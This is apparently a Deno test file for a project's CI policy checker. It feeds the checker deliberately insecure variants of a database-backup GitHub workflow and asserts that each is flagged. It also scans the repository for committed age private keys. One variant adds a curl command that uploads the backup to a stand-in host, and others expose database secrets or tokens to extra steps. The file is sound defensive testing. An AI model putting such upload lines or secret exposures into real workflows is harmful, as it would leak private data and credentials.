  ['not removing the readable archive', () => changedFull(t => swap(t, `          trap 'rm -rf "$work"' EXIT\n`, '')), 'private temporary folder'],
  ['removing the readable archive only on success', () =>
    changedFull(t => swap(swap(t, `          trap 'rm -rf "$work"' EXIT\n`, ''), '          echo "made=true"', '          rm -rf "$work"\n          echo "made=true"')), 'private temporary folder'],
  ['printing the readable archive', () => changedFull(t => swap(t, FULL_MKDIR, FULL_MKDIR + '          tar -xzOf "$work/delve-full-database.tar.gz" manifest.json\n')), 'touches the readable backup'],
  ['copying the readable archive into the workspace', () => changedFull(t => swap(t, FULL_MKDIR, FULL_MKDIR + '          cp -r "$work" backups/\n')), 'touches the readable backup'],
  ['writing the full backup into the run summary', () =>
    changedFull(t => swap(t, FULL_MKDIR, FULL_MKDIR + '          echo done >> "$GITHUB_STEP_SUMMARY"\n')), 'sends'],
  ['sending the full backup with curl', () =>
    changedFull(t => swap(t, FULL_MKDIR, FULL_MKDIR + '          curl -T "$out" https://example.invalid/\n')), 'sends'],
  ['the database secret in the key check', () => changedFull(t => swap(t, FULL_CHECK_ENV, FULL_CHECK_ENV + '          SUPABASE_DB_URL: ${{ secrets.SUPABASE_DB_URL }}\n')), 'database secret'],
  ['the database secret given to another step', () =>
    changedFull(t => swap(t, "      - name: Install age\n        if: steps.check.outputs.ready == 'true'\n",
      "      - name: Install age\n        if: steps.check.outputs.ready == 'true'\n" + FULL_DB_ENV)), 'database secret'],
  ['the database secret for the whole workflow', () =>
    changedFull(t => swap(t, 'permissions:\n  contents: read\n', 'permissions:\n  contents: read\n\nenv:\n  SUPABASE_DB_URL: ${{ secrets.SUPABASE_DB_URL }}\n')), 'workflow-wide env'],
  ['another secret in the full backup', () => changedFull(t => swap(t, FULL_DB_ENV, FULL_DB_ENV + '          GEMINI_API_KEY: ${{ secrets.GEMINI_API_KEY }}\n')), 'needs only the database secret'],
  ['the workflow token in the full backup', () => changedFull(t => swap(t, FULL_DB_ENV, FULL_DB_ENV + '          GH_TOKEN: ${{ github.token }}\n')), 'token'],
  ['the full backup with write access', () => changedFull(t => swap(t, 'permissions:\n  contents: read\n', 'permissions:\n  contents: write\n')), 'contents: read'],
  ['the full backup cancelled by the next one', () => changedFull(t => swap(t, '  cancel-in-progress: false\n', '  cancel-in-progress: true\n')), 'never cancel'],
  ['the full backup sharing the question bank\'s concurrency group', () => changedFull(t => swap(t, '  group: full-database-backup\n', '  group: backup\n')), 'its own concurrency group'],
  ['the full backup on another schedule', () => changedFull(t => swap(t, "    - cron: '7 7 * * *'\n", "    - cron: '7 7 * * 0'\n")), 'daily at 07:07'],
  ['the full backup on pushes', () => changedFull(t => swap(t, 'on:\n  schedule:\n', 'on:\n  push:\n  schedule:\n')), 'runs on push'],
  ['the full backup with a longer timeout', () => changedFull(t => swap(t, '    timeout-minutes: 45\n', '    timeout-minutes: 360\n')), '45-minute'],
  ['shell tracing in the full backup', () => changedFull(t => swap(t, '          umask 077\n', '          umask 077\n          set -x\n')), 'traces'],
  ['a cache in the full backup', () => changedFull(t => t + `
      - uses: actions/cache@0057852bfaa89a56745cba8c7296529d2fc39830 # v4.3.0
        with:
          path: encrypted-full-backup/
          key: full
`), 'keeps files'],
  ['an action of the full backup on a moving tag', () =>
    changedFull(t => t.replace(/actions\/upload-artifact@[0-9a-f]{40}/, 'actions/upload-artifact@v4')), 'pinned'],
  ['the full backup leaving the token on the runner', () => changedFull(t => swap(t, '        with:\n          persist-credentials: false\n', '')), 'persist-credentials'],
  ['the full backup\'s key check not masking each key', () => changedFull(t => swap(t, MASK_LINE, '')), 'mask'],
  ['the full backup accepting a private key', () => changedFull(t => swap(t, '              exit 1\n              ;;\n', '              true\n              ;;\n')), 'private key'],
  ['the full backup reading the key from a variable', () =>
    changedFull(t => swap(t, '${{ secrets.BACKUP_AGE_RECIPIENT }}', '${{ vars.BACKUP_AGE_RECIPIENT }}')), 'variable'],
  ['the full backup printing a word of the key', () =>
    changedFull(t => swap(t, `          printf '%s\\n' $words >`, `          echo "checked $k"\n          printf '%s\\n' $words >`)), 'outside the lines'],
  ['installing PostgreSQL without a key to encrypt to', () =>
    changedFull(t => swap(t, "      - name: Install the PostgreSQL 18 client\n        if: steps.check.outputs.ready == 'true'\n", '      - name: Install the PostgreSQL 18 client\n')), 'without a key'],
  ['the full backup tool run from the key check', () => changedFull(t => swap(t, '          export LC_ALL=C\n', '          export LC_ALL=C\n          deno task full-backup --out /tmp/x.tar.gz\n')), 'full database backup tool'],
  ['the full backup tool in another workflow', () =>
    changed('daily-questions.yml', swap(text('daily-questions.yml'), '            deno task schedule-daily $REBUILD\n', '            deno task schedule-daily $REBUILD\n            deno task full-backup --out /tmp/x.tar.gz\n')), 'full database backup tool'],
  ['the full restore in a workflow', () => added('restore.yml', `on: workflow_dispatch
permissions:
  contents: read
jobs:
  restore:
    runs-on: ubuntu-latest
    steps:
      - run: deno task full-restore backup.tar.gz.age key.txt
`), 'full database backup tool'],
  ['the full backup drill left out of the checks', () =>
    changedChecks(t => swap(t, '      - name: Full database backup drill\n        run: deno task full-backup-drill\n', '')), 'full database backup drill'],
  ['the full backup tests left out of the checks', () =>
    changedChecks(t => swap(t, 'tests/daily-pr.test.js tests/full-database-backup.test.js', 'tests/daily-pr.test.js')), 'full-database-backup.test.js'],
  ['the full backup drill allowed to fail', () =>
    changedChecks(t => swap(t, 'run: deno task full-backup-drill\n', 'run: deno task full-backup-drill || true\n')), 'hide a failure'],
];

for (const [what, make, word] of CASES) {
  Deno.test(`the publishing rules catch ${what}`, () => {
    const made = make();
    const problems = Array.isArray(made) ? policyProblems(made, gitignore) : policyProblems(made.files, made.gitignore);
    assert(problems.length > 0, 'nothing was caught');
    assert(problems.some(p => p.includes(word)), `caught, but not for the expected reason (${word}):\n${problems.join('\n')}`);
  });
}

// Code that can make a backup: a workflow could only reach it through these files.
Deno.test('only tools/backup.mjs makes backups outside the tests', async () => {
  const found = [];
  async function walk(dir, rel) {
    for await (const e of Deno.readDir(dir)) {
      const path = rel ? `${rel}/${e.name}` : e.name;
      if (e.isDirectory && !['.git', 'tests', 'backups', 'test-results', '.cache', 'node_modules'].includes(e.name)) {
        await walk(new URL(`${e.name}/`, dir), path);
      } else if (e.isFile && /\.(?:m?js|ts)$/.test(e.name)) {
        const src = await Deno.readTextFile(new URL(e.name, dir));
        if (/(?:from\s+|import\(\s*)['"][^'"]*\/backup\.js['"]|\bcreateBackup\s*\(/.test(src) && path !== 'engine/backup.js') found.push(path);
      }
    }
  }
  await walk(ROOT, '');
  assertEquals(found, ['tools/backup.mjs']);
});

// Code that can make or restore a full database backup: only its own tools reach it.
Deno.test('only the full database backup tools make or restore full backups outside the tests', async () => {
  const found = [];
  async function walk(dir, rel) {
    for await (const e of Deno.readDir(dir)) {
      const path = rel ? `${rel}/${e.name}` : e.name;
      if (e.isDirectory && !['.git', 'tests', 'backups', 'test-results', '.cache', 'node_modules'].includes(e.name)) {
        await walk(new URL(`${e.name}/`, dir), path);
      } else if (e.isFile && /\.(?:m?js|ts)$/.test(e.name)) {
        const src = await Deno.readTextFile(new URL(e.name, dir));
        if (/(?:from\s+|import\(\s*)['"][^'"]*\/full-(?:backup|database)\.js['"]|\b(?:makeFullBackup|restoreFullBackup)\s*\(/.test(src) &&
          !['engine/full-backup.js', 'tools/full-database.js'].includes(path)) found.push(path);
      }
    }
  }
  await walk(ROOT, '');
  assertEquals(found.sort(), ['tools/full-database-backup.mjs', 'tools/full-database-restore.mjs']);
});

// An age private key ("AGE-SECRET-KEY-1" and 58 more characters) must never be in a file git
// could commit. The prefix is split here so this file doesn't contain one.
Deno.test('no age private key is in the repository', async () => {
  const KEY = new RegExp('AGE-SECRET-' + 'KEY-1[0-9A-Z]{58}');
  const found = [];
  async function walk(dir, rel) {
    for await (const e of Deno.readDir(dir)) {
      const path = rel ? `${rel}/${e.name}` : e.name;
      if (e.isDirectory && !['.git', 'backups', 'test-results', '.cache', 'node_modules', '.temp'].includes(e.name)) {
        await walk(new URL(`${e.name}/`, dir), path);
      } else if (e.isFile && KEY.test(new TextDecoder().decode(await Deno.readFile(new URL(e.name, dir))))) {
        found.push(path);
      }
    }
  }
  await walk(ROOT, '');
  assertEquals(found, []);
});
